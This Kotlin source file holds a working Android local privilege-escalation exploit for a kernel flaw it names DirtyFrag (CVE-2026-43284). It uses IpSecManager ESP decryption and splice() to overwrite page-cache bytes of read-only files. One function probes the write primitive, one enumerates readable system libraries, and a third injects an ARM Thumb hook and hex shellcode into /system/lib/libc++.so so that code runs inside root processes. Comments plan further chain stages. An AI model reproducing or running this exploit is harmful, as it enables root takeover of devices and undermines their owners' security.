package io.github.ghostlock.dace

import android.content.Context
import android.net.IpSecAlgorithm
import android.net.IpSecManager
import android.net.IpSecTransform
import android.util.Log
import java.io.File
import java.io.RandomAccessFile
import java.net.DatagramSocket
import java.net.InetAddress
import java.security.SecureRandom
import javax.crypto.Cipher
import javax.crypto.spec.SecretKeySpec

/**
 * DirtyFrag (CVE-2026-43284) probe.
 *
 * The point of this class is to answer ONE question with a machine-checkable
 * result, before any of the expensive parts (crash_dump bridge, kernel module,
 * libc++ hook) are ported to this device:
 *
 *     can an ordinary app on dace turn a read-only file's page-cache page into
 *     a writable buffer, using only IpSecManager and splice()?
 *
 * It writes 16 controlled bytes over the first block of a file the app itself
 * owns, then re-reads the file.  If [probe] reports ok=true, the primitive is
 * live on this kernel and the rest of the chain is engineering rather than
 * uncertainty.
 *
 * Why no CAP_NET_ADMIN: the SA is installed by netd on our behalf through
 * IpSecManager.buildTransportModeTransform(); the app only ever touches its own
 * UDP socket.  That is what makes this route interesting on a device where
 * untrusted_app and shell both have CAP_NET_ADMIN outside their bounding set.
 */
object DirtyFrag {
    private const val TAG = "GhostLockDF"

    init {
        runCatching { System.loadLibrary("ghostlock") }
            .onFailure { Log.e(TAG, "loadLibrary(ghostlock): $it") }
    }

    private external fun nativeSendEsp(
        encapPort: Int,
        spi: Int,
        senderPort: Int,
        path: String,
        offset: Int,
        seq: Int,
        iv: ByteArray,
    ): Int

    /** 16 bytes, exactly one AES block. */
    private val DESIRED = "DIRTYFRAG-PROBE!".toByteArray(Charsets.US_ASCII).also {
        require(it.size == 16) { "desired must be 16 bytes, was ${it.size}" }
    }

    /**
     * Run the whole probe and return a single line that can be grepped out of
     * logcat, e.g.
     *
     *   df-probe rc=0 old=4141... after=444952... ok=true
     */
    /** What this app can actually open, measured rather than assumed.
     *  The page-cache primitive only reaches files we can open read-only, so the
     *  carrier for the next stage (libc++ shellcode, the .ko blob) has to come
     *  out of this list.  SELinux rules alone are not enough: `allow
     *  untrusted_app vendor_file dir { read open }` is about directories, and
     *  whether the file class is granted through an attribute is exactly what
     *  nobody should be guessing at.
     */
    fun readable(): String {
        val paths = listOf(
            "/system/lib/libc++.so",
            "/system/lib/libbase.so",
            "/vendor/lib/libbinderdebug.so",
            "/vendor/lib/modules/adsp_loader_dlkm.ko",
            "/apex/com.android.runtime/bin/crash_dump32",
            "/system/etc/selinux/plat_sepolicy.cil",
        )
        val sb = StringBuilder("df-read")
        for (p in paths) {
            val r = runCatching {
                java.io.FileInputStream(p).use { ins ->
                    val b = ByteArray(4)
                    val n = ins.read(b)
                    "ok:$n"
                }
            }.getOrElse { "${it.javaClass.simpleName}" }
            sb.append(' ').append(p.substringAfterLast('/')).append('=').append(r)
        }
        Log.i(TAG, sb.toString())
        return sb.toString()
    }

    fun probe(ctx: Context): String {
        // DEVICE-PROTECTED storage, not ctx.filesDir.  Right after a reboot the
        // watch is still locked, so credential-encrypted /data/user/0 does not
        // exist yet and creating the test file there fails with ENOENT --
        // measured 21:41 on the first clean-boot run, which killed the thread
        // before it reached the interesting part.  DE storage is available
        // before unlock, and the exploit must not depend on the user having
        // unlocked anyway.
        val de = ctx.createDeviceProtectedStorageContext()
        val f = File(de.filesDir, "dftest.bin")
        de.filesDir.mkdirs()
        // 64 KiB, and we patch 8 KiB in: a small file on this device lives
        // INLINE in the f2fs inode (mount shows inline_data), where there is no
        // page-cache page to splice -- measured 21:05, splice() -> EINVAL at
        // offset 0 of a 4 KiB file.  Past the inline limit the file is
        // block-mapped and splice works.
        val OFF = 8192
        f.writeBytes(ByteArray(65536) { 0x41 })
        RandomAccessFile(f, "r").use {
            it.seek(OFF.toLong())
            it.readFully(ByteArray(16))
        }

        var encap: IpSecManager.UdpEncapsulationSocket? = null
        var spiObj: IpSecManager.SecurityParameterIndex? = null
        var transform: IpSecTransform? = null
        try {
            val ipsec = ctx.getSystemService(Context.IPSEC_SERVICE) as IpSecManager
            val loopback = InetAddress.getByName("127.0.0.1")
            encap = ipsec.openUdpEncapsulationSocket()
            spiObj = ipsec.allocateSecurityParameterIndex(loopback)

            val key = ByteArray(32).also { SecureRandom().nextBytes(it) }
            // A free UDP port for the sender; the transform is bound to it so
            // the kernel accepts the encapsulated packet as coming from the SA.
            val senderPort = DatagramSocket(0).use { it.localPort }

            transform = IpSecTransform.Builder(ctx)
                .setEncryption(IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, key))
                .setIpv4Encapsulation(encap, senderPort)
                .buildTransportModeTransform(loopback, spiObj)

            val old = ByteArray(16)
            RandomAccessFile(f, "r").use { it.seek(OFF.toLong()); it.readFully(old) }

            // Decryption is P = D(C) xor IV.  Send C = the file's current block
            // and choose IV = D(C) xor desired, and the plaintext written in
            // place is exactly `desired` -- no need to know anything else.
            val aes = Cipher.getInstance("AES/ECB/NoPadding")
            aes.init(Cipher.DECRYPT_MODE, SecretKeySpec(key, "AES"))
            val d = aes.doFinal(old)
            val iv = ByteArray(16) { (d[it].toInt() xor DESIRED[it].toInt()).toByte() }

            val rc = nativeSendEsp(encap.port, spiObj.spi, senderPort, f.absolutePath, OFF, 1, iv)
            Thread.sleep(250)

            val after = ByteArray(16)
            RandomAccessFile(f, "r").use { it.seek(OFF.toLong()); it.readFully(after) }
            val ok = after.contentEquals(DESIRED)
            val line = "df-probe rc=$rc old=${hex(old)} after=${hex(after)} ok=$ok"
            Log.i(TAG, line)
            return line
        } catch (t: Throwable) {
            val line = "df-probe failed: ${t.javaClass.simpleName}: ${t.message}"
            Log.e(TAG, line, t)
            return line
        } finally {
            runCatching { transform?.close() }
            runCatching { spiObj?.close() }
            runCatching { encap?.close() }
        }
    }

    // ---- sentry hook experiment -------------------------------------------
    //
    // The first 4 bytes of std::__1::basic_ostream<char>::sentry::sentry are
    // replaced with a Thumb B.W to a payload that lives in a locale function
    // init never calls.  The payload runs prctl(PR_SET_NAME,"DFHIT"), then
    // re-executes the two instructions it displaced (push {r4,lr}; mov r4,r0)
    // and branches back to sentry+4, so the function behaves exactly as before
    // and the only observable effect is a renamed thread in uid-0 processes.
    //
    // Nothing is written to disk: this is a page-cache edit and a reboot clears
    // it.  Offsets are file offsets, converted from the ELF vaddrs in the pulled
    // libc++.so (sentry 0x442c0 -> 0x432c0).
    //
    // THE PAYLOAD MUST LIVE IN THE SAME 4 KiB PAGE AS THE HOOK.  It used to sit
    // at 0x52528, fourteen pages away, and that was a real defect: the write
    // lands in the page cache only, never dirties the page, and a page that gets
    // evicted comes back from disk with the original bytes -- at which point the
    // branch lands in the middle of some untouched libc++ instruction and the
    // process dies with no prctl trace.  Landing inside page 0x43 makes hook and
    // payload resident together, so one page either holds both or neither.
    //
    // The landing site is basic_istream<wchar_t>::seekg (vaddr 0x440b8, 220
    // bytes).  The page has no zero padding at all -- it is packed with
    // basic_ostream methods -- so a function has to be sacrificed, and a
    // wide-character stream seek is the one nothing on this path calls.
    private const val LIBCXX = "/system/lib/libc++.so"
    private const val SENTRY_OFF = 0x432c0
    private const val PAYLOAD_OFF = 0x430b8

    fun hookLibcxx(ctx: Context): String {
        val hook = byteArrayOf(0xff.toByte(), 0xf7.toByte(), 0xfa.toByte(), 0xbe.toByte())
        val payload = hexToBytes(
            "2de98f100f2005a100220023ac2700dfbde88f1010b5044600f0f8b844464849540000bf"
        )
        if (payload.size != 36) return "df-hook: payload is ${payload.size} bytes, expected 36"

        val f = File(LIBCXX)
        val oldA = ByteArray(16)
        val oldB = ByteArray(48)
        runCatching {
            RandomAccessFile(f, "r").use { it.seek(SENTRY_OFF.toLong()); it.readFully(oldA) }
            RandomAccessFile(f, "r").use { it.seek(PAYLOAD_OFF.toLong()); it.readFully(oldB) }
        }.onFailure { return "df-hook: cannot read $LIBCXX ($it)" }

        val regionA = hook + oldA.copyOfRange(4, 16)
        val regionB = payload + oldB.copyOfRange(36, 48)

        var encap: IpSecManager.UdpEncapsulationSocket? = null
        var spiObj: IpSecManager.SecurityParameterIndex? = null
        var transform: IpSecTransform? = null
        try {
            val ipsec = ctx.getSystemService(Context.IPSEC_SERVICE) as IpSecManager
            val loopback = InetAddress.getByName("127.0.0.1")
            encap = ipsec.openUdpEncapsulationSocket()
            spiObj = ipsec.allocateSecurityParameterIndex(loopback)
            val key = ByteArray(32).also { SecureRandom().nextBytes(it) }
            val senderPort = DatagramSocket(0).use { it.localPort }
            transform = IpSecTransform.Builder(ctx)
                .setEncryption(IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, key))
                .setIpv4Encapsulation(encap, senderPort)
                .buildTransportModeTransform(loopback, spiObj)

            val aes = Cipher.getInstance("AES/ECB/NoPadding")
            aes.init(Cipher.DECRYPT_MODE, SecretKeySpec(key, "AES"))

            var seq = 100
            var sent = 0
            // PAYLOAD FIRST, HOOK LAST.  The other order leaves a window in which
            // sentry already branches to a landing site that still holds the code
            // we are about to replace, so every process that calls into streams
            // during that window runs the old function with foreign arguments.
            // Measured 2026-11-05 18:13: system_server died with SIGSEGV at
            // 0xfffffff4 while the hook was going in ahead of the payload.
            for ((base, region) in listOf(PAYLOAD_OFF to regionB, SENTRY_OFF to regionA)) {
                var i = 0
                while (i < region.size) {
                    val want = region.copyOfRange(i, i + 16)
                    val old = ByteArray(16)
                    RandomAccessFile(f, "r").use { it.seek((base + i).toLong()); it.readFully(old) }
                    val d = aes.doFinal(old)
                    val iv = ByteArray(16) { (d[it].toInt() xor want[it].toInt()).toByte() }
                    val rc = nativeSendEsp(
                        encap.port, spiObj.spi, senderPort, LIBCXX, base + i, seq++, iv
                    )
                    if (rc != 0) return "df-hook: send at ${Integer.toHexString(base + i)} rc=$rc"
                    sent++
                    i += 16
                }
            }
            Thread.sleep(300)

            val nowA = ByteArray(16)
            val nowB = ByteArray(36)
            RandomAccessFile(f, "r").use { it.seek(SENTRY_OFF.toLong()); it.readFully(nowA) }
            RandomAccessFile(f, "r").use { it.seek(PAYLOAD_OFF.toLong()); it.readFully(nowB) }
            val line = "df-hook sent=$sent sentry_ok=${nowA.contentEquals(regionA)} " +
                "payload_ok=${nowB.contentEquals(payload)} hook=${hex(nowA.copyOfRange(0, 4))}"
            Log.i(TAG, line)
            // A wrong patch kills init and panics the kernel within milliseconds,
            // taking logcat with it.  Persist the verdict first.
            runCatching { File(f.parentFile, "dfhook.log").writeText(line + "\n") }
            return line
        } catch (t: Throwable) {
            val line = "df-hook failed: ${t.javaClass.simpleName}: ${t.message}"
            Log.e(TAG, line, t)
            return line
        } finally {
            runCatching { transform?.close() }
            runCatching { spiObj?.close() }
            runCatching { encap?.close() }
        }
    }

    private fun hexToBytes(s: String): ByteArray =
        ByteArray(s.length / 2) { s.substring(it * 2, it * 2 + 2).toInt(16).toByte() }

    private fun hex(b: ByteArray): String {
        val sb = StringBuilder(b.size * 2)
        for (x in b) sb.append(String.format("%02x", x))
        return sb.toString()
    }
}
